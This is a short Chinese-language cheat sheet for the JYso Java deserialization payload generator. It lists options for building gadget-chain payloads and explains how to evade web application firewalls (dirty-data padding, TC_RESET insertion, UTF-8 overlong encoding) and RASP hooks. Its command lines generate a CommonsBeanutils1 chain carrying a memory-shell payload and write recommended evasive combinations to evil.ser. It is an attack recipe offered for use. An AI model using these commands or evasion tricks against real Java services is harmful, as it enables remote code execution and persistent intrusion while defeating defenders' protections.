# 关键参数与绕过选项

## 输出与编码

- `-f <file>`：写入文件
- `-b64`：整体 Base64 编码

## 兼容 / 类加载相关

- `-i, --inherit`：让 payload 继承 `AbstractTranslet`
- `-mcl`：使用 Mozilla `DefiningClassLoader`
- `-ncs`：强制使用 `org.apache.*.TemplatesImpl` 而不是 `com.sun.*`
- `-rh`：ScriptEngineManager 使用 Rhino
- `-dcfp <name>`：`DefineClassFromParameter` 的自定义参数名

## WAF 绕过

- `-dt <type>`：脏数据类型
  - `1`：随机 Hashable Collections
  - `2`：LinkedList 嵌套
  - `3`：在序列化数据里插入 `TC_RESET`
- `-dl <n>`：脏数据长度；对 type 2 表示嵌套层数
- `-utf`：对 `TC_CLASSDESC` / `TC_PROXYCLASSDESC` / `TC_STRING` 做 UTF-8 overlong encoding

### 示例

```bash
java -jar JYso-<version>.jar -y -g CommonsBeanutils1 -p 'EX-MS-TEXMSFromThread' -dt 1 -dl 50000
```

```bash
java -jar JYso-<version>.jar -y -g CommonsBeanutils1 -p 'EX-MS-TEXMSFromThread' -utf
```

## RASP 绕过

- `-o`：启用更隐蔽的反射/native 方式，绕过常见对 `Runtime`、`URLClassLoader` 等点位的 hook
- wiki 还提到：当前实现支持动态生成混淆类名，默认不带 `qi4l` 关键字

## 推荐组合

### 通用稳妥版

```bash
java -jar JYso-<version>.jar -y -g <payload> -p '<command>' -dt 1 -dl 50000 -o -i -f evil.ser
```

### 极短版

```bash
java -jar JYso-<version>.jar -y -g <payload> -p '<command>' -i -f evil.ser
```
